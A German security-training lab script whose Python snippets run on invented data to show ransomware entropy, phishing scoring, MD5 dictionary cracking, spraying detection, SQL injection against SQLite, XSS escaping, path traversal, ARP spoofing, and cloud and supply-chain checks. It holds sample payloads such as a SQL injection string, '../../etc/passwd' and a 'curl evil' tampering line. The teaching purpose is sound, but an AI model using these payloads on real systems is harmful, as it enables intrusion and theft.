#!/usr/bin/env bash
# Modul 2: Bedrohungen und Angriffe. Echte Auswertungen (Entropie, hashlib, sqlite3, email) an erfundenen Daten; Angriffe werden nur als harmlose Nachbildung gegen Testdaten gezeigt.
. "$(dirname "$0")/../lab.sh"
lab_up
step "1. Malware und Ransomware: Entropie als Hinweis auf Verschlüsselung (echte Berechnung an Testdateien)"
python3 - <<'PY'
import math, zlib, random, collections
def ent(b):
    c = collections.Counter(b); n = len(b); return -sum(v / n * math.log2(v / n) for v in c.values())
random.seed(7)
text = ('Quartalsbericht Umsatz Kosten Gewinn ' * 200).encode(); zuf = bytes(random.randrange(256) for _ in range(len(text)))
for n, b in [('Text (Klartext)', text), ('komprimiert', zlib.compress(text)), ('Zufall/verschlüsselt', zuf)]:
    print('%-22s %6d Bytes  Entropie %.2f Bit/Byte' % (n, len(b), ent(b)))
print('Ransomware-Hinweis: viele Dateien plötzlich mit Entropie nahe 8 und neuer Endung (Modellregel).')
PY
step "2. Social Engineering: Phishing-Merkmale in einer erfundenen E-Mail auswerten (Modul email)"
cat > phish.eml <<'M'
From: "IT-Support" <support@l1b.example>
To: anna@lab.example
Subject: DRINGEND: Konto wird in 24 Stunden gesperrt
Content-Type: text/plain

Bitte bestätigen Sie sofort Ihr Passwort: http://lab.example.login-pruefung.invalid/anmelden
M
python3 - <<'PY'
import email, re
m = email.message_from_file(open('phish.eml')); body = m.get_payload()
punkte = 0
if re.search(r'dringend|sofort|gesperrt', m['Subject'] + body, re.I): punkte += 1; print('Druck/Dringlichkeit: ja')
if 'lab.example' not in m['From']: punkte += 1; print('Absenderdomäne passt nicht zu lab.example: ja')
link = re.search(r'https?://([^/\s]+)', body).group(1)
if not link.endswith('lab.example'): punkte += 1; print('Link führt zu', link, '(endet nicht auf lab.example)')
if 'Passwort' in body: punkte += 1; print('Fragt Zugangsdaten ab: ja')
print('Punkte:', punkte, 'von 4 ->', 'Phishing-Verdacht melden' if punkte >= 3 else 'prüfen')
PY
step "3. Passwortangriffe: Wörterbuch gegen schwache Hashes, Spraying im Anmeldeprotokoll (echt, erfundene Daten)"
python3 - <<'PY'
import hashlib, collections
ziel = {'anna': hashlib.md5(b'sommer2026').hexdigest(), 'ben': hashlib.md5(b'Xk9!vQ2#mLp7').hexdigest()}
wl = ['123456', 'passwort', 'sommer2026', 'qwertz']
for u, h in ziel.items():
    treffer = [w for w in wl if hashlib.md5(w.encode()).hexdigest() == h]
    print('%-5s %s' % (u, 'GEKNACKT: ' + treffer[0] if treffer else 'nicht im Wörterbuch'))
salt = b'zufall'; print('Mit Salz und 50000 PBKDF2-Runden dauert jeder Versuch länger:', hashlib.pbkdf2_hmac('sha256', b'sommer2026', salt, 50000).hex()[:16], '...')
log = [('203.0.113.7', u) for u in ['anna', 'ben', 'cem', 'dora', 'emil']] + [('198.51.100.2', 'anna')] * 6
ip = collections.defaultdict(set); n = collections.Counter()
for a, u in log: ip[a].add(u); n[a] += 1
for a in ip: print('%-14s Versuche %d, verschiedene Konten %d -> %s' % (a, n[a], len(ip[a]), 'Spraying' if len(ip[a]) >= 4 else ('Brute Force' if n[a] >= 5 else 'normal')))
PY
step "4. Webangriffe: SQL-Injection gegen SQLite (echt), XSS-Maskierung und Pfadtraversierung"
python3 - <<'PY'
import sqlite3, html, os
db = sqlite3.connect(':memory:'); db.execute('create table u(name text, pw text)'); db.executemany('insert into u values(?,?)', [('anna', 'a1'), ('ben', 'b2')])
eingabe = "x' OR '1'='1"
print('unsicher  :', db.execute("select name from u where name='%s'" % eingabe).fetchall())
print('geprüft   :', db.execute('select name from u where name=?', (eingabe,)).fetchall())
print('XSS roh   :', '<script>alert(1)</script>'); print('XSS escaped:', html.escape('<script>alert(1)</script>'))
basis = '/srv/www'
for p in ['bild.png', '../../etc/passwd']:
    ziel = os.path.realpath(os.path.join(basis, p)); print('%-20s -> %-18s %s' % (p, ziel, 'erlaubt' if ziel.startswith(basis + '/') else 'ABGELEHNT'))
PY
step "5. Netzwerkangriffe: doppelte MAC im ARP-Bestand und Anfragen je Quelle (Auswertung erfundener Daten)"
python3 - <<'PY'
import collections
arp = [('192.0.2.1', 'aa:aa:aa:00:00:01'), ('192.0.2.20', 'aa:aa:aa:00:00:14'), ('192.0.2.66', 'aa:aa:aa:00:00:01')]
m = collections.defaultdict(list)
for ip, mac in arp: m[mac].append(ip)
for mac, ips in m.items(): print(mac, ips, 'VERDACHT ARP-Spoofing (Gateway-MAC doppelt)' if len(ips) > 1 else 'ok')
anfragen = [('198.51.100.%d' % (i % 3), i) for i in range(300)] + [('203.0.113.50', i) for i in range(900)]
c = collections.Counter(a for a, _ in anfragen)
for a, n in c.most_common(): print('%-15s %4d Anfragen %s' % (a, n, '-> DDoS-Verdacht' if n > 500 else ''))
PY
step "6. Cloud und Container: öffentliche Buckets und Dockerfile-Fehler finden (echte Dateianalyse)"
cat > buckets.json <<'J'
[{"name": "backup-2026", "public": true, "encrypted": false}, {"name": "logs-intern", "public": false, "encrypted": true}]
J
cat > Dockerfile <<'D'
FROM python:latest
ENV API_KEY=abc123-geheim
RUN pip install flask
CMD ["python", "app.py"]
D
python3 - <<'PY'
import json, re
for b in json.load(open('buckets.json')):
    print('%-14s %s' % (b['name'], ['ok' if not b['public'] and b['encrypted'] else 'FEHLKONFIGURATION: ' + ', '.join(x for x, v in [('öffentlich', b['public']), ('unverschlüsselt', not b['encrypted'])] if v)][0]))
d = open('Dockerfile').read()
for regel, text in [(r'FROM \S+:latest', 'Tag latest (nicht reproduzierbar)'), (r'(KEY|SECRET|PASSWORD)=', 'Geheimnis im Image'), (r'^(?!.*USER ).*$', 'kein USER gesetzt (läuft als root)')]:
    if (re.search(regel, d, re.M) if 'USER' not in regel else 'USER ' not in d): print('Befund:', text)
PY
step "7. Lieferkette: unveränderte Abhängigkeit per Hash prüfen (echt mit hashlib)"
echo "def f(): return 1" > lib.py; sha256sum lib.py > lib.lock; sha256sum -c lib.lock
echo "def f(): os.system('curl evil')" >> lib.py; sha256sum -c lib.lock 2>&1 | head -1
python3 - <<'PY'
sbom = [('flask', '3.0.0'), ('werkzeug', '3.0.1'), ('altlib', '0.9')]; schwach = {'altlib': 'CVE-0000-0001 (erfundene Kennung)'}
for n, v in sbom: print('%-9s %-6s %s' % (n, v, schwach.get(n, 'kein Befund in der Beispielliste')))
PY
step "8. Fehlersuche: Indikatoren dem Angriffstyp zuordnen (Regelmodell)"
python3 - <<'PY'
reg = {'Dateien mit neuer Endung, Lösegeldnotiz': 'Ransomware', 'Viele Anmeldungen, viele Konten, ein Quellsystem': 'Password Spraying', 'Zwei IPs mit gleicher MAC': 'ARP-Spoofing', "Hochkomma in Formularfeld, Datenbankfehler": 'SQL-Injection', 'Login-Seite mit fremder Domäne': 'Phishing'}
for i, a in reg.items(): print('%-48s -> %s' % (i, a))
PY
